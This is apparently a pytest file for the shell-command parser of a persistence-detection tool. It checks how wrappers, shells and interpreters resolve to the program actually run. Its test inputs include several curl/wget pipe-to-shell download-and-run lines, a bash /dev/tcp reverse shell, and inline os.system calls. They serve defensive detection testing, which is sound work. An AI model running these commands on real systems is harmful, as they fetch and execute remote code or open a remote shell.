"""Tests for posix/shell.py: which program a command line really runs."""

from __future__ import annotations

import shlex
import time

import pytest
from pyrsistencesniper.core.models import Command
from pyrsistencesniper.posix.shell import parse_command

_SLOW_SECONDS = 2.0


@pytest.mark.parametrize(
    ("command_line", "target", "launcher"),
    [
        ("/usr/local/bin/tool --flag", "/usr/local/bin/tool", ""),
        ("MAILTO=root /opt/job.sh", "/opt/job.sh", ""),
        ("nohup nice -n 10 /opt/job.sh", "/opt/job.sh", ""),
        ("sudo -u www-data /usr/bin/php /srv/x.php", "/srv/x.php", "/usr/bin/php"),
        ("timeout 30 /opt/job.sh", "/opt/job.sh", ""),
        ("env -u HOME FOO=1 /opt/job.sh", "/opt/job.sh", ""),
        ("/bin/sh /etc/rc.local start", "/etc/rc.local", "/bin/sh"),
        ("bash -c '/opt/job.sh --now'", "/opt/job.sh", "bash"),
        ("/bin/sh -c 'exec /usr/sbin/daemon'", "/usr/sbin/daemon", "/bin/sh"),
        ("su - alice -c '/home/alice/run.sh'", "/home/alice/run.sh", "su"),
        ("busybox sh -c /opt/job.sh", "/opt/job.sh", "sh"),
        ("python3.11 /opt/agent.py", "/opt/agent.py", "python3.11"),
    ],
)
def test_program_and_launcher_are_named(
    command_line: str, target: str, launcher: str
) -> None:
    """Wrappers are seen through and interpreters are named as the launcher."""
    assert parse_command(command_line) == Command(target=target, launcher=launcher)


@pytest.mark.parametrize(
    ("command_line", "launcher"),
    [
        ("curl -fsS http://192.0.2.10/x.sh | sh", "sh"),
        ("wget -qO- http://192.0.2.10/x | sudo bash -s", "bash"),
        ("wget -qO- http://192.0.2.10/x | bash -s production", "bash"),
        ("curl -fsS http://192.0.2.10/x.sh | sh -", "sh"),
        ("cat /tmp/payload | python3 -", "python3"),
        ("curl http://192.0.2.10/x |& /bin/sh", "/bin/sh"),
        ("curl -fsS http://192.0.2.10/x.sh | bash >/dev/null 2>&1", "bash"),
    ],
)
def test_output_piped_into_a_bare_interpreter_names_it_as_launcher(
    command_line: str, launcher: str
) -> None:
    """Output fed to a bare interpreter goes through it, named as the launcher."""
    command = parse_command(command_line)

    assert command.launcher == launcher
    assert command.target == command_line.split(maxsplit=1)[0]


@pytest.mark.parametrize(
    "command_line",
    [
        "ps aux | grep cron",
        "cat list.txt | python3 /opt/import.py",
        "/usr/bin/job && sh",
        "/usr/bin/job ; bash",
    ],
)
def test_pipe_into_a_program_or_a_later_command_leaves_the_launcher_empty(
    command_line: str,
) -> None:
    """Only a bare interpreter at the end of the first pipeline runs its input."""
    assert parse_command(command_line).launcher == ""


@pytest.mark.parametrize(
    ("command_line", "target", "launcher"),
    [
        pytest.param(
            "bash -i >& /dev/tcp/192.0.2.1/4444 0>&1", "bash", "", id="reverse_shell"
        ),
        pytest.param(
            "> /var/log/job.log 2>&1 /opt/job.sh", "/opt/job.sh", "", id="leading"
        ),
        pytest.param(
            "python3 2>/dev/null /opt/agent.py",
            "/opt/agent.py",
            "python3",
            id="before_the_script",
        ),
        pytest.param("exec 3>/tmp/fd", "exec", "", id="redirection_alone"),
        pytest.param("/opt/job.sh >", "/opt/job.sh", "", id="operator_at_the_end"),
        pytest.param(
            "timeout 30 >/dev/null /opt/job.sh", "/opt/job.sh", "", id="digits_apart"
        ),
        pytest.param(
            "nice -n 10 >/dev/null /opt/job.sh", "/opt/job.sh", "", id="value_apart"
        ),
        pytest.param(
            "timeout '30'>/dev/null /opt/job.sh", "/opt/job.sh", "", id="quoted_digits"
        ),
        pytest.param(
            "timeout \\30>/dev/null /opt/job.sh", "/opt/job.sh", "", id="escaped_digits"
        ),
        pytest.param(
            "curl -fsS http://192.0.2.10/x |>/dev/null sh",
            "curl",
            "sh",
            id="pipe_then_redirection",
        ),
        pytest.param(
            "/opt/a.sh;>/tmp/f /opt/b.sh | sh",
            "/opt/a.sh",
            "",
            id="end_then_redirection",
        ),
    ],
)
def test_redirections_are_left_out_of_the_words_run(
    command_line: str, target: str, launcher: str
) -> None:
    """A shell runs the words that remain once its redirections are taken out."""
    assert parse_command(command_line) == Command(target=target, launcher=launcher)


@pytest.mark.parametrize(
    ("command_line", "target", "launcher"),
    [
        pytest.param("/opt/x.sh '|' sh", "/opt/x.sh", "", id="quoted_operator"),
        pytest.param(
            "curl http://192.0.2.1/x#frag | sh", "curl", "sh", id="hash_in_a_word"
        ),
        pytest.param("/opt/x.sh # | sh", "/opt/x.sh", "", id="comment"),
        pytest.param("(/opt/x.sh)", "/opt/x.sh", "", id="subshell"),
        pytest.param("/opt/a.sh\n/opt/b.sh | sh", "/opt/a.sh", "", id="newline"),
        pytest.param('"/opt/a\\$b"', "/opt/a$b", "", id="escape_in_double_quotes"),
        pytest.param("/opt/my\\ tool --now", "/opt/my tool", "", id="escaped_blank"),
        pytest.param("/opt/x.sh\\", "/opt/x.sh\\", "", id="trailing_backslash"),
        pytest.param("/opt/x\\\n.sh", "/opt/x.sh", "", id="line_continuation"),
        pytest.param(
            '"/opt/x\\\n.sh"', "/opt/x.sh", "", id="continuation_in_double_quotes"
        ),
        pytest.param("/opt/x.sh\r", "/opt/x.sh\r", "", id="carriage_return"),
    ],
)
def test_line_is_cut_into_words_and_operators_as_sh_cuts_it(
    command_line: str, target: str, launcher: str
) -> None:
    """Quotes, comments, subshells and newlines cut a line as dash and bash cut it."""
    assert parse_command(command_line) == Command(target=target, launcher=launcher)


@pytest.mark.parametrize(
    ("command_line", "target", "launcher"),
    [
        pytest.param("bash -lc '/opt/job.sh --now'", "/opt/job.sh", "bash", id="lc"),
        pytest.param("sh -ec /opt/job.sh", "/opt/job.sh", "sh", id="ec"),
        pytest.param("bash -c +x /opt/job.sh", "/opt/job.sh", "bash", id="c_first"),
        pytest.param("bash --norc -c /opt/job.sh", "/opt/job.sh", "bash", id="norc"),
        pytest.param("bash -O extglob /opt/run.sh", "/opt/run.sh", "bash", id="O"),
        pytest.param("bash +o history /opt/run.sh", "/opt/run.sh", "bash", id="plus"),
        pytest.param(
            "bash --rcfile /etc/x.rc /opt/run.sh", "/opt/run.sh", "bash", id="rcfile"
        ),
        pytest.param("sh /opt/run.sh -c four", "/opt/run.sh", "sh", id="script_c"),
        pytest.param("sh -- /opt/run.sh", "/opt/run.sh", "sh", id="end_of_options"),
        pytest.param("bash -c", "bash", "bash", id="c_without_command"),
    ],
)
def test_shell_runs_its_command_string_or_its_script(
    command_line: str, target: str, launcher: str
) -> None:
    """A -c among the options runs the first operand; otherwise that is the script."""
    assert parse_command(command_line) == Command(target=target, launcher=launcher)


@pytest.mark.parametrize(
    ("command_line", "target", "launcher"),
    [
        pytest.param("sh - /opt/x.sh", "/opt/x.sh", "sh", id="script"),
        pytest.param("bash -x - /opt/x.sh arg", "/opt/x.sh", "bash", id="after_flag"),
        pytest.param("/bin/dash - /opt/x.sh", "/opt/x.sh", "/bin/dash", id="dash"),
        pytest.param("sh -c - /opt/job.sh", "/opt/job.sh", "sh", id="command_string"),
        pytest.param("bash -", "bash", "", id="standard_input"),
        pytest.param("sh -- -", "-", "sh", id="script_named_dash"),
        pytest.param("bash - -x", "-x", "bash", id="script_named_like_an_option"),
    ],
)
def test_lone_dash_ends_a_shells_options(
    command_line: str, target: str, launcher: str
) -> None:
    """A lone - ends a shell's options as -- does, and the next word is its script."""
    assert parse_command(command_line) == Command(target=target, launcher=launcher)


@pytest.mark.parametrize(
    "command_line",
    [
        pytest.param("fish --command '/opt/x.sh --now'", id="command"),
        pytest.param("fish --command=/opt/x.sh", id="command_attached"),
        pytest.param("fish -c /opt/x.sh", id="c"),
        pytest.param("fish -C '/opt/x.sh --now'", id="init_command"),
        pytest.param("fish --comm '/opt/x.sh --now'", id="abbreviated"),
    ],
)
def test_fish_runs_the_command_its_options_carry(command_line: str) -> None:
    """fish takes its -c and -C commands as option values, parsed as command lines."""
    assert parse_command(command_line) == Command(target="/opt/x.sh", launcher="fish")


@pytest.mark.parametrize(
    "command_line",
    [
        pytest.param("fish -d 3 /opt/x.fish", id="debug_value"),
        pytest.param("fish /opt/x.fish", id="script"),
    ],
)
def test_fish_runs_the_script_after_its_options(command_line: str) -> None:
    """fish runs the word after its options and their values as its script."""
    assert parse_command(command_line) == Command(target="/opt/x.fish", launcher="fish")


@pytest.mark.parametrize(
    ("command_line", "target", "launcher"),
    [
        pytest.param(
            "flock -n /tmp/lock -c '/opt/job.sh --now'",
            "/opt/job.sh",
            "flock",
            id="flock_shell_command",
        ),
        pytest.param("flock /tmp/lock -c", "flock", "flock", id="flock_empty"),
        pytest.param("flock -n /tmp/lock /opt/job.sh", "/opt/job.sh", "", id="flock"),
        pytest.param(
            "/usr/bin/time -o /tmp/t.log /opt/job.sh", "/opt/job.sh", "", id="time_o"
        ),
        pytest.param("time -f %e /opt/job.sh", "/opt/job.sh", "", id="time_f"),
        pytest.param(
            "env -S '/opt/job.sh --now' extra", "/opt/job.sh", "", id="env_split"
        ),
        pytest.param(
            "env -S 'python3 -u' /opt/agent.py",
            "/opt/agent.py",
            "python3",
            id="env_split_interpreter",
        ),
        pytest.param("env -iu HOME /opt/job.sh", "/opt/job.sh", "", id="env_cluster"),
        pytest.param("env - /opt/job.sh", "/opt/job.sh", "", id="env_dash"),
        pytest.param("env A-B=1 /opt/job.sh", "/opt/job.sh", "", id="env_setting"),
        pytest.param("env -a name /opt/job.sh", "/opt/job.sh", "", id="env_argv0"),
        pytest.param(
            "env --argv0=name /opt/job.sh", "/opt/job.sh", "", id="env_argv0_attached"
        ),
        pytest.param(
            "env --argv0 name /opt/job.sh", "/opt/job.sh", "", id="env_argv0_long"
        ),
        pytest.param(
            "sudo --user root /opt/job.sh", "/opt/job.sh", "", id="sudo_long_value"
        ),
        pytest.param("sudo -D /srv /opt/job.sh", "/opt/job.sh", "", id="sudo_chdir"),
        pytest.param("sudo -h host /opt/job.sh", "/opt/job.sh", "", id="sudo_host"),
        pytest.param(
            "sudo -hhost /opt/job.sh", "/opt/job.sh", "", id="sudo_host_attached"
        ),
        pytest.param(
            "sudo --host host /opt/job.sh", "/opt/job.sh", "", id="sudo_host_long"
        ),
        pytest.param("sudo -h", "sudo", "", id="sudo_help"),
        pytest.param(
            "sudo -h -u root /opt/job.sh", "/opt/job.sh", "", id="sudo_help_then_option"
        ),
        pytest.param("nice -n 5 -- /opt/job.sh", "/opt/job.sh", "", id="end_marker"),
        pytest.param(
            "timeout --preserve-status 30 /opt/job.sh",
            "/opt/job.sh",
            "",
            id="long_flag",
        ),
        pytest.param("timeout 30", "timeout", "", id="nothing_wrapped"),
        pytest.param("nohup FOO=1 /opt/job.sh", "FOO=1", "", id="setting_run"),
    ],
)
def test_wrappers_run_what_follows_their_own_arguments(
    command_line: str, target: str, launcher: str
) -> None:
    """Each wrapper skips its own options, values and operands as the program does."""
    assert parse_command(command_line) == Command(target=target, launcher=launcher)


@pytest.mark.parametrize(
    ("command_line", "target", "launcher"),
    [
        pytest.param("nice --adj 5 /opt/x.sh", "/opt/x.sh", "", id="nice"),
        pytest.param("timeout --sig KILL 5 /opt/x.sh", "/opt/x.sh", "", id="timeout"),
        pytest.param("flock --wa 1 /tmp/lock /opt/x.sh", "/opt/x.sh", "", id="flock"),
        pytest.param("sudo --us root /opt/x.sh", "/opt/x.sh", "", id="sudo"),
        pytest.param("su --comm=/opt/x.sh root", "/opt/x.sh", "su", id="su"),
        pytest.param("stdbuf --out L /opt/x.sh", "/opt/x.sh", "", id="stdbuf"),
        pytest.param(
            "/usr/bin/time --out /tmp/t.log /opt/x.sh", "/opt/x.sh", "", id="time"
        ),
        pytest.param("sudo --login /opt/x.sh", "/opt/x.sh", "", id="exact_name_wins"),
        pytest.param("sudo --p x /opt/x.sh", "x", "", id="ambiguous"),
    ],
)
def test_unambiguous_abbreviation_names_its_long_option(
    command_line: str, target: str, launcher: str
) -> None:
    """getopt_long takes an exact name, or the single option an abbreviation begins."""
    assert parse_command(command_line) == Command(target=target, launcher=launcher)


@pytest.mark.parametrize(
    ("command_line", "target", "launcher"),
    [
        pytest.param(
            "runuser -l alice -c '/opt/job.sh'",
            "/opt/job.sh",
            "runuser",
            id="runuser_command",
        ),
        pytest.param(
            "runuser alice -c /opt/job.sh",
            "/opt/job.sh",
            "runuser",
            id="runuser_command_after_user",
        ),
        pytest.param(
            "runuser -u alice -- /opt/job.sh", "/opt/job.sh", "", id="runuser_user"
        ),
        pytest.param("runuser -u alice", "runuser", "", id="runuser_user_alone"),
        pytest.param(
            "su --command=/opt/job.sh alice", "/opt/job.sh", "su", id="su_long"
        ),
        pytest.param("su -c/opt/job.sh alice", "/opt/job.sh", "su", id="su_attached"),
        pytest.param("su alice /opt/run.sh", "/opt/run.sh", "su", id="su_script"),
        pytest.param(
            "su alice -- -c /opt/job.sh", "/opt/job.sh", "su", id="su_shell_arguments"
        ),
        pytest.param("su - alice", "su", "", id="su_login_shell"),
    ],
)
def test_switching_user_runs_the_command_or_shell_given(
    command_line: str, target: str, launcher: str
) -> None:
    """su and runuser run a -c command, a -u command, or the user's shell."""
    assert parse_command(command_line) == Command(target=target, launcher=launcher)


@pytest.mark.parametrize(
    ("command_line", "target"),
    [
        pytest.param("python3 -W ignore /opt/agent.py", "/opt/agent.py", id="W"),
        pytest.param("python3 -m http.server 8000", "python3", id="module"),
        pytest.param(
            "python3 --check-hash-based-pycs always /opt/agent.py",
            "/opt/agent.py",
            id="python_long_value",
        ),
        pytest.param("python3 - /opt/agent.py", "python3", id="python_input"),
        pytest.param("perl -I /opt/lib /opt/tool.pl", "/opt/tool.pl", id="perl_I"),
        pytest.param("perl -M strict /opt/x.pl", "/opt/x.pl", id="perl_M"),
        pytest.param("perl - /opt/tool.pl", "perl", id="perl_input"),
        pytest.param(
            "ruby --encoding UTF-8 /opt/tool.rb", "/opt/tool.rb", id="ruby_encoding"
        ),
        pytest.param(
            "ruby --enable gems /opt/tool.rb", "/opt/tool.rb", id="ruby_enable"
        ),
        pytest.param("ruby -X /opt /opt/x.rb", "/opt/x.rb", id="ruby_X"),
        pytest.param(
            "node --require /opt/hook.js /srv/app.js", "/srv/app.js", id="require"
        ),
        pytest.param(
            "php -S 0.0.0.0:8080 -t /srv/www /srv/router.php",
            "/srv/router.php",
            id="php_server",
        ),
        pytest.param("awk 'BEGIN { system(\"id\") }'", "awk", id="awk_program"),
        pytest.param(
            "awk -F: -f /opt/report.awk /etc/passwd", "/opt/report.awk", id="awk_file"
        ),
    ],
)
def test_interpreter_target_follows_its_options(command_line: str, target: str) -> None:
    """Option values are skipped; inline code or a module targets the interpreter."""
    assert parse_command(command_line).target == target


@pytest.mark.parametrize(
    ("command_line", "target", "launcher"),
    [
        pytest.param(
            "perl -MData::Dumper /opt/x.pl", "/opt/x.pl", "perl", id="module_path"
        ),
        pytest.param("perl -MEnglish /opt/x.pl", "/opt/x.pl", "perl", id="module_e"),
        pytest.param(
            "perl -Mfeature=say /opt/x.pl", "/opt/x.pl", "perl", id="module_import"
        ),
        pytest.param("perl -CSE /opt/x.pl", "/opt/x.pl", "perl", id="unicode"),
        pytest.param("perl -d:Trace /opt/x.pl", "/opt/x.pl", "perl", id="debugger"),
        pytest.param("perl -Dxe 1 /opt/x.pl", "1", "perl", id="debug_flags"),
        pytest.param("perl -0777 /opt/x.pl", "/opt/x.pl", "perl", id="octal"),
        pytest.param("perl -0xFOO /opt/x.pl", "/opt/x.pl", "perl", id="hex_cut_short"),
        pytest.param("perl -V:osname /opt/x.pl", "/opt/x.pl", "perl", id="config"),
        pytest.param("perl -ie 'print 1'", "print 1", "perl", id="in_place"),
        pytest.param(
            "ruby -W:no-deprecated /opt/x.rb", "/opt/x.rb", "ruby", id="ruby_category"
        ),
        pytest.param("ruby -W0 /opt/x.rb", "/opt/x.rb", "ruby", id="ruby_level"),
        pytest.param("ruby -Ku /opt/x.rb", "/opt/x.rb", "ruby", id="ruby_kanji_code"),
        pytest.param("ruby -ie 'puts 1'", "puts 1", "ruby", id="ruby_in_place"),
    ],
)
def test_switch_argument_ends_a_cluster_of_perl_or_ruby_letters(
    command_line: str, target: str, launcher: str
) -> None:
    """A perl or ruby switch takes its argument from its word, ending the letters."""
    assert parse_command(command_line) == Command(target=target, launcher=launcher)


@pytest.mark.parametrize(
    "command_line",
    [
        "python3 -c 'import os; os.system(\"id\")'",
        "perl -de 0",
        "perl -lne 'print'",
        "perl -0777e 'print'",
        "ruby -W2e 'puts 1'",
        "ruby -Kue 'puts 1'",
    ],
)
def test_inline_code_makes_the_interpreter_the_target(command_line: str) -> None:
    """Code given on the command line makes the interpreter itself the target."""
    program = command_line.split(maxsplit=1)[0]

    assert parse_command(command_line) == Command(target=program, launcher=program)


def test_nested_shells_are_followed_to_the_program() -> None:
    """A shell that starts a shell still ends at the program it runs."""
    command = parse_command("""sh -c "bash -c '/opt/deep.sh'" """)

    assert command.target == "/opt/deep.sh"
    assert command.launcher == "sh"


@pytest.mark.parametrize(
    ("program", "levels", "target"),
    [
        pytest.param("sh -c", 4, "/opt/deep.sh", id="shell_at_the_bound"),
        pytest.param("sh -c", 5, "sh", id="shell_past_the_bound"),
        pytest.param("env -S", 4, "/opt/deep.sh", id="split_at_the_bound"),
        pytest.param("env -S", 5, "env", id="split_past_the_bound"),
    ],
)
def test_nesting_is_read_four_levels_deep(
    program: str, levels: int, target: str
) -> None:
    """Past four nested command strings, the program holding the rest is the target."""
    command_line = "/opt/deep.sh"
    for _level in range(levels):
        command_line = f"{program} {shlex.quote(command_line)}"

    assert parse_command(command_line).target == target


def test_any_depth_of_wrappers_is_seen_through() -> None:
    """Thousands of nested wrappers lead to the program as one wrapper does."""
    command = parse_command("nohup " * 5000 + "/opt/job.sh")

    assert command == Command(target="/opt/job.sh")


def test_long_digit_run_before_a_letter_is_read_in_linear_time() -> None:
    """A name of a long digit run and a final letter is read in linear time."""
    started = time.perf_counter()

    command = parse_command("1" * 20_000 + "x")

    assert command == Command(target="1" * 20_000 + "x")
    assert time.perf_counter() - started < _SLOW_SECONDS


def test_unbalanced_quote_still_yields_a_program() -> None:
    """A quote left open runs to the line's end, and the line yields its program."""
    assert parse_command("/opt/job.sh 'unterminated").target == "/opt/job.sh"


@pytest.mark.parametrize("command_line", ["   ", "FOO=1 BAR=2"])
def test_line_without_a_program_yields_an_empty_command(command_line: str) -> None:
    """Blanks or variable settings alone yield no target and no launcher."""
    assert parse_command(command_line) == Command()
